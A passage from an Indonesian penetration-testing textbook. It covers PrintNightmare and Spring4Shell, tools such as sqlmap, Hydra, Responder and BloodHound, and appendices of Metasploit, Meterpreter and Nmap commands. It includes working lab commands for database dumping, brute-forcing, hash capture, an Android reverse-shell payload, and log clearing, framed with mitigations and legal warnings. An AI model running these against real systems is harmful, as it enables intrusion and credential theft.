controller, menjadikannya target bernilai tinggi.  
**48.2 Mekanisme Teknis**  
Kerentanan memungkinkan penyerang yang terautentikasi (bahkan sebagai  
pengguna biasa) untuk menginstal "driver printer" berbahaya. Karena Print Spooler  
berjalan dengan hak SYSTEM, memuat driver berbahaya memberikan eksekusi kode  
dengan hak tertinggi — baik secara lokal (privilege escalation) maupun jarak jauh  
(RCE) dalam kondisi tertentu.  
**48.3 Dampak pada Active Directory**  
Karena Print Spooler sering berjalan di domain controller, PrintNightmare menjadi  
jalur berbahaya menuju kompromi domain penuh. Ini menautkan dengan materi  
serangan Active Directory (Bab 30).  
**48.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Terapkan patch; nonaktifkan Print Spooler pada server yang tak memerlukannya (terutama DC); |  
| batasi instalasi driver |    |  
| Pelajaran |  Layanan default yang tak terpakai memperbesar permukaan serang; matikan yang tak perlu |  
| PrintNi |  ghtmare menguatkan prinsip "kurangi permukaan serang": domain |  
  
   
controller tidak perlu mencetak, jadi Print Spooler di sana sebaiknya dimatikan.  
**49. Spring4Shell (CVE-2022-22965)**  
**49.1 Latar Belakang**  
Spring4Shell, diungkap pada Maret 2022, adalah kerentanan eksekusi kode jarak jauh  
dalam Spring Framework — salah satu kerangka kerja Java paling populer untuk  
aplikasi web. Muncul tak lama setelah Log4Shell, ia menambah kekhawatiran tentang  
keamanan ekosistem Java.  
**49.2 Mekanisme Teknis**  
Kerentanan memanfaatkan mekanisme *data binding* Spring yang memetakan parameter permintaan HTTP ke objek Java. Dengan memanipulasi parameter yang mengakses properti objek kelas tertentu (melalui class.module.classLoader ), penyerang dapat memodifikasi perilaku aplikasi dan, dalam konfigurasi tertentu (mis. Spring  
MVC di atas Tomcat sebagai WAR), menulis web shell ke server.  
**49.3 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Perbarui Spring Framework; perbarui JDK; WAF untuk memblokir pola eksploitasi |  
| Pelajaran |  Fitur binding otomatis yang nyaman dapat membuka vektor serangan; batasi binding |  
  
   
**49.4 Benang Merah Bagian VII**  
Kelima kerentanan ini — Heartbleed, Log4Shell, Dirty COW, PrintNightmare, Spring4Shell — berbeda dalam teknologi tetapi berbagi pelajaran yang sama: kelemahan dalam komponen yang *tersebar luas* menghasilkan dampak global; input tak tepercaya yang mencapai mekanisme kuat (interpreter, lookup, binding, driver) adalah pola berbahaya yang berulang; dan respons terbaik selalu kombinasi dari **patch cepat, inventaris komponen, pengurangan permukaan serang, dan**  
**pertahanan berlapis** .  
B A G I A N V I I I  
**Pendalaman Perkakas Pelengkap**  
Metasploit adalah pusat, tetapi penguji andal menguasai ekosistem alat di  
sekitarnya. Bagian ini membahas perkakas penting yang melengkapi Metasploit  
dalam setiap tahap pengujian.  
**50. Burp Suite: Proksi Pengujian Web**  
**50.1 Peran**  
Burp Suite adalah platform pengujian keamanan aplikasi web paling banyak dipakai.  
Ia bekerja sebagai *proxy* yang duduk di antara browser dan server, memungkinkan  
penguji menangkap, memeriksa, dan memodifikasi setiap permintaan dan respons  
HTTP.  
**50.2 Komponen Utama**  
  
|  |  |  
| - | - |  
| **Komponen** |  **Fungsi** |  
| Proxy |  Menangkap & memodifikasi lalu lintas HTTP/S |  
| Repeater |  Mengirim ulang permintaan dengan modifikasi manual |  
| Intruder |  Otomasi serangan (fuzzing, brute-force parameter) |  
| Scanner (Pro) |  Pemindaian kerentanan otomatis |  
| Decoder |  Enkode/dekode data (Base64, URL, dll) |  
| Comparer |  Membandingkan respons |  
  
   
**50.3 Alur Dasar**  
Penguji mengonfigurasi browser untuk menggunakan Burp sebagai proxy (biasanya  
127.0.0.1:8080), memasang sertifikat CA Burp untuk HTTPS, lalu menjelajah aplikasi  
target. Setiap permintaan tertangkap dan dapat dikirim ke Repeater untuk  
eksperimen manual atau Intruder untuk otomasi.  
**50.4 Hubungan dengan Metasploit**  
Burp unggul dalam analisis dan manipulasi lapisan aplikasi web yang halus, sementara Metasploit unggul dalam eksploitasi terotomasi dan payload. Keduanya  
sering dipakai berdampingan: Burp untuk menemukan dan memahami kerentanan  
web, Metasploit untuk menghasilkan payload atau mengeksploitasi layanan  
pendukung.  
**51. sqlmap: Otomasi SQL Injection**  
**51.1 Peran**  
sqlmap mengotomatiskan deteksi dan eksploitasi kerentanan SQL injection. Ia  
mendukung berbagai teknik (boolean-based, time-based, error-based, UNION-based)  
dan banyak sistem database.  
**51.2 Penggunaan Dasar (Lab)**  
**Deteksi dan enumerasi database sqlmap -u "http://192.168.56.101/vuln.php?id=1" --dbs # Enumerasi tabel dalam database tertentu sqlmap -u "http://192.168.56.101/vuln.php?id=1" -D dvwa --tables # Mengambil data kolom sqlmap -u "http://192.168.56.101/vuln.php?id=1" -D dvwa -T users --dump # Dengan cookie sesi (untuk area terautentikasi) sqlmap -u "..." --cookie="PHPSESSID=abc; security=low"**  
**51.3 Opsi Penting**  
  
|  |  |  
| - | - |  
| **Opsi** |  **Fungsi** |  
| --dbs |  Enumerasi database |  
| --tables |  Enumerasi tabel |  
| --dump |  Mengambil data |  
| --os-shell |  Mencoba shell OS (bila memungkinkan) |  
| --level / --risk |  Kedalaman & agresivitas pengujian |  
| --batch |  Mode non-interaktif |  
  
   
**51.4 Mitigasi (Pengingat)**  
Seluruh kelas SQL injection dicegah dengan *prepared statements* /parameterized  
query, validasi input, dan prinsip least privilege pada akun database. sqlmap adalah  
pengingat kuat mengapa praktik ini wajib.  
**52. Wireshark: Analisis Paket**  
**52.1 Peran**  
Wireshark adalah penganalisis protokol jaringan yang menangkap dan menampilkan  
lalu lintas secara detail paket-demi-paket. Bagi penguji, ia berguna untuk  
memverifikasi apa yang terjadi di kabel saat eksploitasi, memahami protokol, dan (di  
lab) mengamati data yang dikirim plaintext.  
**52.2 Konsep Penting**  
  
|  |  |  
| - | - |  
| **Fitur** |  **Fungsi** |  
| Capture filter |  Membatasi apa yang ditangkap (mis.  host 192.168.56.101) |  
| Display filter |  Menyaring tampilan (mis.  http,  tcp.port==21) |  
| Follow Stream |  Merekonstruksi percakapan TCP lengkap |  
| Statistics |  Ringkasan protokol & percakapan |  
  
   
**52.3 Contoh Pembelajaran**  
Di laboratorium, menangkap sesi FTP atau Telnet dengan Wireshark memperlihatkan  
kredensial mengalir dalam teks biasa — demonstrasi visual yang kuat tentang  
bahaya protokol tanpa enkripsi. Ini melengkapi pelajaran Bettercap (Bab 27).  
**52.4 Alternatif Baris Perintah**  
**tcpdump untuk capture cepat tcpdump -i eth0 -w capture.pcap host 192.168.56.101 # lalu buka capture.pcap di Wireshark**  
**53. Hydra: Brute-Force Multi-Protokol**  
**53.1 Peran**  
THC-Hydra adalah alat brute-force cepat yang mendukung banyak protokol: SSH, FTP,  
HTTP, RDP, SMB, dan lainnya. Ia menjadi alternatif atau pelengkap modul brute  
Metasploit.  
**53.2 Penggunaan Dasar (Lab)**  
**Brute-force SSH hydra -l msfadmin -P pass.txt ssh://192.168.56.101 # Brute-force FTP dengan daftar pengguna & sandi hydra -L users.txt -P pass.txt** [ftp://192.168.56.101 **# Brute-force form login HTTP POST hydra -l admin -P pass.txt 192.168.56.101 http-post-form \ "/login.php:user=^USER^&pass=^PASS^:Login failed"**](ftp://192.168.56.101 "ftp://192.168.56.101")  
**53.3 Opsi Penting**  
  
|  |  |  
| - | - |  
| **Opsi** |  **Fungsi** |  
| -l / -L |  Pengguna tunggal / daftar pengguna |  
| -p / -P |  Sandi tunggal / daftar sandi |  
| -t |  Jumlah thread paralel |  
| -f |  Berhenti saat login pertama ditemukan |  
| -V |  Verbose (tampilkan setiap percobaan) |  
  
   
**53.4 Mitigasi**  
Brute-force dilawan dengan kata sandi kuat, penguncian akun setelah percobaan  
gagal, MFA, rate limiting, dan pemantauan log autentikasi.  
**54. Responder: Peracunan LLMNR/NBT-NS**  
Hanya untuk laboratorium Active Directory milik sendiri yang terisolasi.  
**54.1 Peran**  
Responder menyalahgunakan protokol resolusi nama fallback Windows (LLMNR dan NBT-NS). Ksebuah komputer gagal menemukan sumber daya melalui DNS, ia  
"berteriak" ke jaringan lokal menanyakan siapa yang memilikinya. Responder menjawab palsu, mengklaim sebagai sumber daya itu, dan menangkap hash  
autentikasi NTLMv2 yang dikirim komputer korban.  
**54.2 Penggunaan (Lab)**  
sudo responder -I eth0  
**Saat klien lab mengetik salah nama share, hash NTLMv2 tertangkap**  
**54.3 Rantai Lengkap**  
Responder → tangkap hash → Hashcat ( -m 5600 ) untuk memecahkan → kredensial  
dipakai pada exploit/windows/smb/psexec Metasploit untuk pergerakan lateral. Ini adalah  
salah satu rantai serangan AD paling umum.  
**54.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi utama |  Nonaktifkan LLMNR dan NBT-NS via Group Policy |  
| Tambahan |  SMB signing; segmentasi; kata sandi kuat untuk melawan cracking |  
  
   
**55. BloodHound: Pemetaan Jalur Serangan AD**  
**55.1 Peran**  
BloodHound memvisualisasikan hubungan dalam Active Directory sebagai graf,  
mengungkap jalur tersembunyi menuju hak istimewa tinggi (mis. Domain Admin). Ia  
menjawab pertanyaan seperti "akun mana yang, jika dikompromi, membuka jalan  
tercepat ke Domain Admin?".  
**55.2 Cara Kerja**  
Komponen pengumpul (SharpHound) mengumpulkan data dari domain — pengguna,  
grup, sesi, ACL, kepercayaan. Data diimpor ke BloodHound yang menggunakan basis  
data graf Neo4j untuk menganalisis dan menampilkan jalur serangan.  
**55.3 Nilai bagi Kedua Sisi**  
Bagi tim penyerang (dengan izin), BloodHound mengidentifikasi jalur serangan  
efisien. Bagi tim bertahan, ia sama berharganya: mengungkap konfigurasi berbahaya  
(mis. hak berlebihan) yang harus diperbaiki sebelum penyerang menemukannya.  
**55.4 Mitigasi yang Dipandu BloodHound**  
Kurangi keanggotaan grup istimewa yang berlebihan.  
Perbaiki ACL yang terlalu permisif.  
Terapkan tiered administration.  
Pantau dan kurangi jalur ke Domain Admin.  
**56. Nikto, Gobuster, dan Penemuan Web**  
**56.1 Nikto: Pemindai Kerentanan Web**  
Nikto memindai server web untuk ribuan masalah umum: berkas berbahaya,  
konfigurasi usang, versi perangkat lunak rentan, dan direktori default.  
nikto -h [http://192.168.56.101](http://192.168.56.101 "http://192.168.56.101")  
**56.2 Gobuster / ffuf / dirb: Penemuan Direktori**  
Alat-alat ini menemukan direktori dan berkas tersembunyi dengan mencoba nama  
dari wordlist — sering mengungkap panel admin, berkas cadangan, atau endpoint API  
yang tidak tertaut.  
**Gobuster gobuster dir -u** [http://192.168.56.101 **-w /usr/share/wordlists/dirb/common.txt # ffuf ffuf -u**](http://192.168.56.101 "http://192.168.56.101") [http://192.168.56.101/FUZZ **-w wordlist.txt # Enumerasi subdomain (dengan izin) gobuster dns -d contoh.lab -w subdomains.txt**](http://192.168.56.101/FUZZ "http://192.168.56.101/FUZZ")  
**56.3 WPScan: Khusus WordPress**  
wpscan --url [http://192.168.56.101/wordpress --enumerate u,vp](http://192.168.56.101/wordpress "http://192.168.56.101/wordpress")  
**56.4 Posisi dalam Alur**  
Penemuan web (Nikto, Gobuster, WPScan) adalah tahap enumerasi untuk aplikasi  
web, melengkapi pemindaian jaringan Nmap. Hasilnya — endpoint, versi, direktori —  
menuntun eksploitasi yang lebih terarah, baik via Metasploit maupun alat web khusus.  
Benang merah Bagian VIII: Metasploit adalah orkestrator, tetapi setiap tahap memiliki alat spesialis yang lebih tajam. Penguji yang matang tahu kapan  
menggunakan Metasploit dan kapan beralih ke Burp, sqlmap, atau Hydra — lalu menyatukan hasilnya.  
B A G I A N I X  
**Wawasan Luas: Domain Keamanan Lain**  
Keamanan tidak berhenti pada eksploitasi layanan jaringan. Bagian ini  
memperluas cakrawala ke nirkabel, faktor manusia, perangkat bergerak,  
kriptografi, serta respons insiden — konteks penting bagi penguji yang utuh.  
**57. Keamanan Nirkabel (Konseptual)**  
Pengujian nirkabel hanya boleh dilakukan terhadap jaringan milik sendiri.  
Menyerang Wi-Fi orang lain melanggar UU ITE.  
**57.1 Evolusi Keamanan Wi-Fi**  
  
|  |  |  
| - | - |  
| **Standar** |  **Status keamanan** |  
| WEP |  Rusak total; dapat dipecahkan dalam menit |  
| WPA (TKIP) |  Lemah; usang |  
| WPA2 (AES) |  Masih umum; rentan serangan handshake offline bila sandi lemah |  
| WPA3 |  Terbaru; memperbaiki banyak kelemahan WPA2 |  
  
   
**57.2 Konsep Serangan WPA2**  
Serangan umum terhadap WPA2-Personal adalah menangkap *4-way handshake* saat  
perangkat terhubung, lalu mencoba memecahkan passphrase secara offline dengan Hashcat (mode 22000) menggunakan wordlist. Ini menegaskan bahwa kekuatan  
WPA2 bergantung pada kekuatan passphrase.  
**57.3 Alat Nirkabel**  
  
|  |  |  
| - | - |  
| **Alat** |  **Fungsi** |  
| aircrack-ng suite |  Capture handshake, cracking |  
| Bettercap |  Modul Wi-Fi & serangan jaringan |  
| Kismet |  Deteksi & monitoring nirkabel |  
| hcxtools |  Konversi capture untuk Hashcat |  
  
   
**57.4 Mitigasi**  
Gunakan WPA3 atau WPA2 dengan passphrase panjang dan acak.  
- Pisahkan jaringan tamu dari jaringan internal.  
Gunakan WPA2-Enterprise (802.1X) di lingkungan korporat.  
Nonaktifkan WPS yang rentan.  
**58. Rekayasa Sosial: Memahami untuk Bertahan**  
**58.1 Mengapa Manusia adalah Target**  
Teknologi dapat ditambal; manusia tidak. Rekayasa sosial memanipulasi psikologi —  
kepercayaan, otoritas, urgensi, rasa takut — untuk membuat korban melakukan  
tindakan yang membahayakan keamanan. Banyak pelanggaran besar bermula bukan  
dari eksploitasi teknis, melainkan dari satu klik pada email phishing.  
**58.2 Jenis Serangan**  
  
|  |  |  
| - | - |  
| **Jenis** |  **Deskripsi** |  
| Phishing |  Email/pesan palsu untuk mencuri kredensial atau menyebar malware |  
| Spear Phishing |  Phishing yang ditargetkan ke individu tertentu |  
| Pretexting |  Membangun skenario palsu untuk memperoleh informasi |  
| Baiting |  Memancing dengan iming-iming (mis. USB "gratis") |  
| Vishing |  Rekayasa sosial via telepon |  
| Tailgating |  Mengikuti masuk ke area fisik terbatas |  
  
   
**58.3 Prinsip Psikologis yang Dieksploitasi**  
**Otoritas** — berpura-pura menjadi atasan/IT.  
**Urgensi** — "akun Anda akan ditutup dalam 1 jam".  
**Kepercayaan sosial** — meniru rekan atau merek tepercaya.  
**Rasa ingin membantu** — memanfaatkan kebaikan korban.  
**58.4 Pertahanan**  
Karena ini menyerang manusia, pertahanannya juga berpusat pada manusia:  
Pelatihan kesadaran keamanan rutin dan simulasi phishing (dengan izin, untuk  
edukasi).  
Budaya "verifikasi dulu" untuk permintaan sensitif.  
MFA sehingga kredensial yang dicuri tidak cukup.  
Proses pelaporan yang mudah untuk email mencurigakan.  
Dalam konteks buku ini, rekayasa sosial dibahas untuk **kesadaran dan pertahanan** . Kampanye phishing yang sebenarnya hanya boleh dilakukan sebagai  
bagian engagement resmi dengan izin tertulis eksplisit.  
**59. Keamanan Perangkat Bergerak (Android, Konseptual)**  
Hanya untuk perangkat/emulator milik sendiri di lab. Memasang payload pada  
perangkat orang lain adalah pelanggaran berat UU ITE dan privasi.  
**59.1 Payload Android di Lab**  
Metasploit mendukung payload Android untuk tujuan pengujian pada perangkat atau  
emulator milik sendiri. Ini digunakan untuk memahami risiko aplikasi dari sumber tak  
tepercaya dan menguji kontrol keamanan perangkat.  
msfvenom -p android/meterpreter/reverse_tcp \ LHOST=192.168.56.1 LPORT=4444 -o uji.apk  
**59.2 Pelajaran Keamanan Mobile**  
Demonstrasi lab ini mengajarkan mengapa pengguna tidak boleh memasang aplikasi  
(APK) dari sumber tidak resmi, dan mengapa izin aplikasi harus ditinjau. Android  
modern memiliki banyak proteksi (Google Play Protect, sandboxing, izin runtime)  
yang mempersulit serangan semacam ini di dunia nyata.  
**59.3 Model Keamanan Mobile**  
  
|  |  |  
| - | - |  
| **Kontrol** |  **Fungsi** |  
| App sandboxing |  Isolasi antar-aplikasi |  
| Izin runtime |  Pengguna menyetujui akses sensitif |  
| Play Protect |  Pemindaian malware |  
| Verified Boot |  Integritas sistem operasi |  
| Enkripsi perangkat |  Melindungi data saat diam |  
  
   
**59.4 Mitigasi bagi Pengguna**  
Instal aplikasi hanya dari toko resmi.  
Tinjau izin yang diminta.  
Perbarui sistem operasi secara rutin.  
Hindari "rooting" yang melemahkan proteksi.  
**60. Kriptografi untuk Penguji**  
**60.1 Mengapa Penting**  
Kriptografi melindungi kerahasiaan dan integritas. Penguji perlu memahaminya untuk  
menilai implementasi, mengenali kelemahan, dan memproses data terenkripsi/hash  
yang ditemukan.  
**60.2 Hashing vs Enkripsi vs Encoding**  
  
|  |  |  |  |  
| - | - | - | - |  
| **Konsep** |  **Arah** |  **Tujuan** |  **Contoh** |  
| Hashing |  Satu arah |  Integritas, simpan sandi |  SHA-256, bcrypt |  
| Enkripsi |  Dua arah (butuh kunci) |  Kerahasiaan |  AES, RSA |  
| Encoding |  Dua arah (tanpa kunci) |  Representasi data |  Base64, URL |  
  
   
Kesalahan umum pemula: mengira Base64 adalah "enkripsi". Base64 hanya  
encoding — siapa pun dapat mendekodenya tanpa kunci. Jangan pernah  
mengandalkannya untuk kerahasiaan.  
**60.3 Simetris vs Asimetris**  
**Simetris** (AES) memakai satu kunci yang sama untuk enkripsi dan dekripsi — cepat, untuk data besar. **Asimetris** (RSA, ECC) memakai pasangan kunci publik-privat —  
untuk pertukaran kunci dan tanda tangan digital. TLS menggabungkan keduanya:  
asimetris untuk pertukaran kunci, simetris untuk data.  
**60.4 Hashing Kata Sandi yang Benar**  
  
|  |  |  
| - | - |  
| **Praktik** |  **Alasan** |  
| Gunakan bcrypt/Argon2/scrypt |  Lambat secara sengaja, melawan brute-force |  
| Salt unik per-pengguna |  Mencegah rainbow table & hash identik |  
| Hindari MD5/SHA1 untuk sandi |  Terlalu cepat, mudah dipecahkan |  
  
   
**60.5 Kesalahan Kriptografi Umum (OWASP A02)**  
Data sensitif dikirim/disimpan tanpa enkripsi.  
Algoritma usang (DES, MD5).  
Kunci yang di-hardcode atau dikelola buruk.  
Pembuatan angka acak yang tidak aman.  
**61. Respons Insiden (Incident Response)**  
**61.1 Dari Ofensif ke Defensif**  
Memahami serangan membuat seseorang menjadi responden insiden yang lebih baik.  
Kpertahanan gagal, respons insiden adalah proses terstruktur untuk menangani  
pelanggaran.  
**61.2 Siklus Respons Insiden (NIST)**  
  
|  |  |  
| - | - |  
| **Fase** |  **Aktivitas** |  
| Preparation |  Kebijakan, alat, pelatihan, baseline |  
| Detection & Analysis |  Identifikasi & memahami insiden |  
| Containment |  Membatasi penyebaran |  
| Eradication |  Menghapus ancaman |  
| Recovery |  Memulihkan operasi normal |  
| Lessons Learned |  Evaluasi & perbaikan |  
  
   
**61.3 Apa yang Dicari Responden**  
Responden mencari indikator kompromi (IoC): proses mencurigakan, koneksi jaringan  
anomali (mis. reverse shell keluar), berkas asing, akun baru, perubahan log.  
Pengetahuan tentang teknik Metasploit (migrasi proses, persistence, reverse shell)  
membantu responden tahu apa yang harus dicari.  
**61.4 Forensik Dasar**  
Pelihara rantai bukti (chain of custody).  
Ambil citra memori dan disk sebelum mengubah sistem.  
Analisis log terpusat (SIEM).  
Korelasikan dengan kerangka MITRE ATT&CK.  
**62. Threat Hunting dan Tren Keamanan**  
**62.1 Threat Hunting Proaktif**  
Berbeda dari respons yang reaktif, *threat hunting* secara proaktif mencari penyerang  
yang mungkin sudah ada di dalam jaringan tetapi belum terdeteksi. Pemburu  
membuat hipotesis (mis. "jika penyerang memakai teknik X, kita akan melihat artefak  
Y") lalu mencarinya dalam data.  
**62.2 Peran MITRE ATT&CK**  
ATT&CK menyediakan kosakata bersama untuk taktik dan teknik penyerang.  
Pemburu memetakan deteksi mereka ke matriks ini untuk mengidentifikasi celah —  
teknik mana yang bisa dilakukan Metasploit tetapi tidak terdeteksi oleh kontrol saat  
ini.  
**62.3 Tren Keamanan Kontemporer**  
  
|  |  |  
| - | - |  
| **Tren** |  **Implikasi** |  
| Cloud security |  Permukaan serang bergeser ke konfigurasi cloud (IAM, bucket) |  
| Container/Kubernetes |  Isolasi & konfigurasi baru untuk diamankan |  
| Zero Trust |  Tidak mempercayai apa pun secara default |  
| Supply chain |  Fokus pada integritas dependensi (pasca Log4Shell) |  
| AI dalam keamanan |  Deteksi berbasis ML & otomasi, di kedua sisi |  
  
   
**62.4 Keamanan Cloud Singkat**  
Di era cloud, banyak pelanggaran bukan dari eksploitasi server melainkan dari kesalahan konfigurasi: bucket penyimpanan publik, kredensial IAM berlebihan, kunci  
API yang bocor di repositori kode. Prinsip least privilege dan manajemen rahasia  
menjadi makin sentral.  
**62.5 Penutup Bagian IX**  
Keamanan adalah bidang yang luas dan terus berkembang. Metasploit dan teknik  
dalam buku ini adalah fondasi yang kuat, tetapi penguji sejati terus belajar — mengikuti kerentanan baru, teknologi baru, dan selalu berpegang pada etika. Keterampilan tumbuh melalui latihan berkelanjutan di lingkungan yang sah.  
**Lampiran A: Referensi Perintah Lengkap**  
Lampiran ini mengumpulkan perintah yang paling sering dipakai, dikelompokkan per-  
alat, sebagai rujukan cepat saat berlatih di laboratorium.  
**A.1 Perintah Inti msfconsole**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| help \[perintah\] |  Bantuan umum atau untuk perintah tertentu |  
| version |  Versi Metasploit |  
| banner |  Menampilkan banner acak |  
| search |  Mencari modul |  
| use |  Memilih modul |  
| use |  Memilih modul dari hasil search terakhir |  
| back |  Keluar dari modul aktif |  
| info \[modul\] |  Detail modul |  
| show options |  Parameter modul |  
| show advanced |  Opsi lanjutan |  
| show payloads |  Payload kompatibel |  
| show targets |  Target yang didukung |  
| show evasion |  Modul evasion |  
| set |  Menetapkan parameter |  
| setg |  Parameter global |  
| unset |  Menghapus parameter |  
| unset all |  Menghapus semua parameter |  
  
   
  
|  |  |  
| - | - |  
| **check** |  **Uji kerentanan tanpa eksploitasi** |  
| exploit/  run |  Menjalankan modul |  
| exploit -j |  Menjalankan sebagai job latar |  
| exploit -z |  Jangan berinteraksi dengan sesi setelah berhasil |  
| sessions -l |  Daftar sesi |  
| sessions -i |  Berinteraksi dengan sesi |  
| sessions -k |  Mengakhiri sesi |  
| sessions -u |  Upgrade shell ke Meterpreter |  
| jobs/  jobs -K |  Daftar / hentikan semua job |  
| connect |  Netcat sederhana bawaan |  
| route |  Mengelola rute pivoting |  
| save |  Menyimpan konfigurasi |  
| spool |  Menyimpan keluaran ke berkas |  
| load |  Memuat plugin |  
| exit/  quit |  Keluar |  
  
   
**A.2 Perintah Database**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| db_status |  Status koneksi database |  
| db_nmap |  Nmap terintegrasi |  
| db_import |  Impor hasil scan |  
| db_export -f xml |  Ekspor data |  
| workspace |  Daftar workspace |  
| workspace -a |  Tambah workspace |  
| workspace -d |  Hapus workspace |  
| hosts |  Daftar host |  
| hosts -d |  Hapus host |  
| services |  Daftar layanan |  
| services -p |  Saring berdasarkan port |  
| services -S |  Saring berdasarkan kata kunci |  
| vulns |  Daftar kerentanan |  
| creds |  Daftar kredensial |  
| loot |  Daftar loot |  
| notes |  Catatan |  
  
   
**A.3 Opsi msfvenom**  
  
|  |  |  
| - | - |  
| **Opsi** |  **Fungsi** |  
| -p |  Menentukan payload |  
| -l |  Daftar (payloads, encoders, formats, nops) |  
| -f |  Format keluaran |  
| -o |  Berkas keluaran |  
| -e |  Encoder |  
| -i |  Jumlah iterasi encoding |  
| -b |  Karakter buruk yang dihindari |  
| -a |  Arsitektur (x86, x64) |  
| --platform |  Platform target |  
| -n |  Menambah NOP sled |  
| -s |  Ukuran maksimum payload |  
| LHOST= LPORT= |  Parameter payload |  
  
   
**A.4 Perintah Meterpreter — Lengkap**  
**Sistem**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| sysinfo |  Info sistem |  
| getuid |  Pengguna saat ini |  
| getpid |  PID Meterpreter |  
| getprivs |  Hak istimewa |  
| ps |  Daftar proses |  
| kill |  Menghentikan proses |  
| migrate |  Pindah proses |  
| execute -f |  Menjalankan program |  
| shell |  Shell native |  
| getsystem |  Eskalasi ke SYSTEM |  
| steal_token |  Mencuri token (lab) |  
| background |  Sembunyikan sesi |  
| sysinfo |  Informasi OS |  
  
   
**Sistem Berkas**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| pwd / cd / ls |  Navigasi |  
| cat |  Tampilkan isi |  
| download |  Unduh dari target |  
| upload |  Unggah ke target |  
| edit |  Sunting berkas |  
| mkdir / rmdir |  Buat/hapus direktori |  
| rm |  Hapus berkas |  
| search -f |  Cari berkas |  
  
   
***Jaringan***  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| ipconfig / ifconfig |  Konfigurasi jaringan |  
| route |  Tabel rute |  
| arp |  Tabel ARP |  
| netstat |  Koneksi aktif |  
| portfwd add/delete |  Penerusan port |  
| run autoroute |  Menambah rute pivot |  
  
   
**Pengumpulan & Pemeliharaan (Lab)**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| hashdump |  Hash kata sandi |  
| screenshot |  Tangkapan layar |  
| idletime |  Lama idle pengguna |  
| clearev |  Menghapus log (hanya lab, dicatat) |  
| run post/ |  Menjalankan modul post |  
| load |  Memuat ekstensi (mis. kiwi) |  
  
   
**A.5 Opsi Nmap yang Sering Dipakai**  
  
|  |  |  
| - | - |  
| **Opsi** |  **Fungsi** |  
| -sS |  SYN scan |  
| -sT |  TCP connect scan |  
| -sU |  UDP scan |  
| -sV |  Deteksi versi |  
| -O |  Deteksi OS |  
| -A |  Agresif |  
| -p- |  Semua port |  
| -p 1-1000 |  Rentang port |  
| -T4 |  Timing cepat |  
| -Pn |  Lewati host discovery |  
| -sn |  Host discovery saja |  
| -sC |  Skrip default |  
| --script |  Skrip NSE tertentu |  
| -oX / -oN / -oG |  Keluaran XML/normal/grepable |  
| -v / -vv |  Verbositas |  
  
   
**A.6 Skrip NSE yang Berguna**  
  
|  |  |  
| - | - |  
| **Skrip** |  **Fungsi** |  
| smb-vuln-ms17-010 |  Deteksi EternalBlue |  
| smb-enum-shares |  Enumerasi share SMB |  
| smb-enum-users |  Enumerasi pengguna SMB |  
| http-enum |  Enumerasi direktori web |  
| http-shellshock |  Deteksi Shellshock |  
| ftp-anon |  Cek FTP anonim |  
| ssh-brute |  Brute-force SSH |  
| dns-zone-transfer |  Uji zone transfer |  
| vuln |  Kategori semua skrip kerentanan |  
  
   
**Lampiran B: Referensi Port dan Layanan**  
Tabel berikut mengumpulkan port TCP/UDP yang paling relevan bagi penguji, beserta catatan keamanannya. Menghafal port umum mempercepat interpretasi hasil pemindaian.  
  
|  |  |  |  |  
| - | - | - | - |  
| **Port** |  **Proto** |  **Layanan** |  **Catatan keamanan** |  
| 20/21 |  TCP |  FTP |  Kredensial plaintext; mode anonim; backdoor vsftpd |  
| 22 |  TCP |  SSH |  Target brute-force; kunci lemah |  
| 23 |  TCP |  Telnet |  Plaintext; harus dinonaktifkan |  
| 25 |  TCP |  SMTP |  Open relay; enumerasi user (VRFY) |  
| 53 |  TCP/UDP |  DNS |  Zone transfer; DNS tunneling |  
| 67/68 |  UDP |  DHCP |  Rogue DHCP; starvation |  
| 69 |  UDP |  TFTP |  Tanpa autentikasi; transfer berkas |  
| 79 |  TCP |  Finger |  Enumerasi pengguna (usang) |  
| 80 |  TCP |  HTTP |  Permukaan aplikasi web |  
| 88 |  TCP |  Kerberos |  Kerberoasting; AS-REP roasting |  
| 110 |  TCP |  POP3 |  Email plaintext |  
| 111 |  TCP/UDP |  RPCbind |  Enumerasi layanan RPC/NFS |  
| 123 |  UDP |  NTP |  Amplifikasi DDoS |  
  
   
  
|  |  |  |  |  
| - | - | - | - |  
| **135** |  **TCP** |  **MSRPC** |  **Enumerasi Windows** |  
| 137-139 |  TCP/UDP |  NetBIOS |  Enumerasi nama & share |  
| 143 |  TCP |  IMAP |  Email |  
| 161/162 |  UDP |  SNMP |  Community string default (public) |  
| 389 |  TCP |  LDAP |  Enumerasi direktori |  
| 443 |  TCP |  HTTPS |  Web terenkripsi; Heartbleed historis |  
| 445 |  TCP |  SMB |  EternalBlue; enumerasi share; psexec |  
| 512-514 |  TCP |  r-services |  rlogin/rsh/rexec; tepercaya tanpa sandi |  
| 587 |  TCP |  SMTP submission |  Email |  
| 636 |  TCP |  LDAPS |  LDAP terenkripsi |  
| 873 |  TCP |  rsync |  Berbagi berkas tanpa auth |  
| 993/995 |  TCP |  IMAPS/POP3S |  Email terenkripsi |  
| 1433 |  TCP |  MSSQL |  xp_cmdshell; kredensial lemah |  
| 1521 |  TCP |  Oracle DB |  TNS; enumerasi SID |  
| 2049 |  TCP |  NFS |  Share yang salah konfigurasi |  
| 3306 |  TCP |  MySQL |  Kredensial lemah; akses jarak jauh |  
| 3389 |  TCP |  RDP |  BlueKeep; brute-force |  
| 5432 |  TCP |  PostgreSQL |  Kredensial lemah |  
| 5900 |  TCP |  VNC |  Kata sandi lemah; tanpa enkripsi |  
  
   
  
|  |  |  |  |  
| - | - | - | - |  
| **5985/5986** |  **TCP** |  **WinRM** |  **Eksekusi jarak jauh Windows** |  
| 6379 |  TCP |  Redis |  Tanpa auth; RCE |  
| 6667 |  TCP |  IRC |  Backdoor UnrealIRCd |  
| 8080 |  TCP |  HTTP-alt |  Tomcat Manager; panel admin |  
| 8180 |  TCP |  HTTP-alt |  Tomcat (Metasploitable) |  
| 9200 |  TCP |  Elasticsearch |  Tanpa auth; kebocoran data |  
